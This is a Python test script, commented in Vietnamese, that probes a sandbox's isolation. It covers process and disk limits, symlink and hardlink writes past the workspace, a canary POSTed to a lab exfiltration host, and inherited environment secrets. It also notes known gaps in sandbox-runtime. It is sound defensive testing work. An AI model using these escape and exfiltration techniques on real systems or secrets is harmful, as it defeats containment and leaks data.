"""Sáu probe tấn công sandbox (gồm probe biến môi trường). Chạy BÊN TRONG sandbox.

Mỗi probe trả về "blocked" (control đã chặn) hoặc "LEAKED" (lọt). Mọi kết quả khác coi như lọt.
Probe được thiết kế có giới hạn: không làm treo máy nếu lỡ chạy ngoài sandbox.
"""
import errno
import json
import os
import subprocess
import sys
import tempfile
import urllib.error
import urllib.request

# File mồi do lab/setup.sh tạo sẵn, nằm NGOÀI workspace. Không bao giờ trỏ vào file hệ thống thật.
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL_URL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")


def failure(probe: str, exc: OSError, expected: tuple[int, ...]) -> str:
    """Keep raw diagnostics off stdout so run_probes.py remains valid JSON."""
    number = getattr(exc, "errno", None)
    print(json.dumps({"probe": probe, "exception": type(exc).__name__,
                      "errno": number, "message": str(exc)}), file=sys.stderr)
    return "blocked" if number in expected else f"error: {exc}"


def fork_probe(n: int = 500) -> str:
    """Kỳ vọng: giới hạn PIDs (vd. --pids-limit=128) chặn trước khi tạo đủ n process."""
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(["sleep", "5"]))
        return "LEAKED"                                  # tạo đủ n process → không có giới hạn
    except OSError as exc:
        return failure("fork_bomb", exc, (errno.EAGAIN,))
    finally:
        for p in procs:
            p.kill()
            p.wait()


def _writable_path(candidates: list[str]) -> str | None:
    """Thư mục đầu tiên thật sự ghi được. Không ghi được một chỗ thì kẻ tấn công ghi chỗ khác."""
    for d in candidates:
        try:
            with tempfile.NamedTemporaryFile(dir=d, prefix="d24-write-") as f:
                f.write(b"x")
            return os.path.join(d, "d24_fill.bin")
        except OSError:
            continue
    return None


def disk_probe(mb: int = 256, path: str | None = None) -> str:
    """Kỳ vọng: tmpfs có size (vd. 64m) hoặc quota báo hết chỗ trước khi ghi đủ mb.

    Probe này đo GIỚI HẠN DUNG LƯỢNG, không đo quyền ghi: nó ghi vào chỗ đầu tiên ghi được
    (D24_FILL_PATH, /tmp, rồi workspace) và chỉ tính "blocked" khi gặp lỗi hết chỗ/quota.
    Trước đây EPERM ở /tmp cũng tính là blocked — với srt trên macOS, /tmp không ghi được nên
    probe báo blocked giả, trong khi workspace ghi thoải mái.

    Lưu ý: sandbox-runtime (srt) KHÔNG giới hạn tài nguyên — chỉ chạy srt thì probe này và fork_probe
    sẽ lọt. Đó là residual risk thật; giới hạn tài nguyên đến từ container/cgroup (sandbox/runner.py).
    """
    path = path or os.environ.get("D24_FILL_PATH") or _writable_path(["/tmp", WORKSPACE])
    if path is None:
        return "error: không tìm được chỗ nào ghi được để thử giới hạn dung lượng"
    existed = os.path.exists(path)                       # chỉ dọn file do chính probe tạo ra
    try:
        with open(path, "xb") as f:                       # never truncate a pre-existing file
            for _ in range(mb):
                f.write(os.urandom(1 << 20))
                f.flush()
        return "LEAKED"
    except OSError as e:
        return failure("disk_fill", e, (errno.ENOSPC, errno.EDQUOT, errno.EFBIG))
    finally:
        if not existed and os.path.isfile(path):
            os.remove(path)


def _write_through(make_link, link: str) -> str:
    created = False
    try:
        make_link(OUTSIDE, link)
        created = True
        with open(link, "a") as f:
            f.write("x")                                 # ghi xuyên link → chạm file ngoài workspace
        return "LEAKED"
    except OSError as exc:
        # EXDEV/ENOENT indicate an invalid fixture, not a verified permission denial.
        return failure(make_link.__name__, exc, (errno.EPERM, errno.EACCES, errno.EROFS))
    finally:
        if created and os.path.lexists(link):
            os.remove(link)


def symlink_probe() -> str:
    """Kỳ vọng: đích thật của symlink nằm ngoài vùng ghi → bị từ chối."""
    return _write_through(os.symlink, os.path.join(WORKSPACE, "evil_symlink"))


def hardlink_probe() -> str:
    """sandbox-runtime tự nêu hard link là giới hạn đã biết: nếu lọt, ghi vào residual risk."""
    result = _write_through(os.link, os.path.join(WORKSPACE, "evil_hardlink"))
    if not result.startswith("error: [Errno 18]"):
        return result
    # EXDEV: không tạo được link mới qua mount. Thử link TẠO SẴN từ ngoài sandbox (srt tự nêu là giới hạn).
    pre = os.path.join(WORKSPACE, "pre_link")
    if not os.path.exists(pre):
        return result                                    # không có fixture → vẫn là "error", không phải blocked
    try:
        before = os.stat(OUTSIDE).st_size
        with open(pre, "a") as f:
            f.write("x")                                 # 1 byte, ghi xuyên inode dùng chung
        return "LEAKED" if os.stat(OUTSIDE).st_size > before else "error: pre_link không trỏ tới file ngoài"
    except OSError as exc:
        return failure("pre_link", exc, (errno.EPERM, errno.EACCES, errno.EROFS))


def exfil_probe(canary: str) -> str:
    """Kỳ vọng: egress proxy từ chối (exfil.lab không có trong allowlist). srt đặt sẵn HTTP(S)_PROXY."""
    try:
        with urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3):
            pass
        return "LEAKED"
    except urllib.error.HTTPError as exc:
        print(json.dumps({"probe": "exfiltration", "http_status": exc.code,
                          "message": str(exc)}), file=sys.stderr)
        return "blocked" if exc.code == 403 else f"error: {exc}"
    except OSError as exc:
        reason = getattr(exc, "reason", exc)
        if isinstance(reason, OSError):
            return failure("exfiltration", reason, (errno.ENETUNREACH, errno.EHOSTUNREACH))
        return failure("exfiltration", exc, ())


def environment_probe(canary: str) -> str:
    """Bounded read of one fake credential: filesystem isolation does not strip env."""
    if not canary.startswith("LOGIX_CANARY_") or len(canary) < 20:
        raise ValueError("probe requires a nonempty lab canary")
    exposed = os.environ.get("LOGIX_API_KEY") == canary
    print(json.dumps({"probe": "environment_secret", "exposed": exposed,
                      "reason": "inherited canary" if exposed else "canary absent from environment"}),
          file=sys.stderr)
    return "LEAKED" if exposed else "blocked"
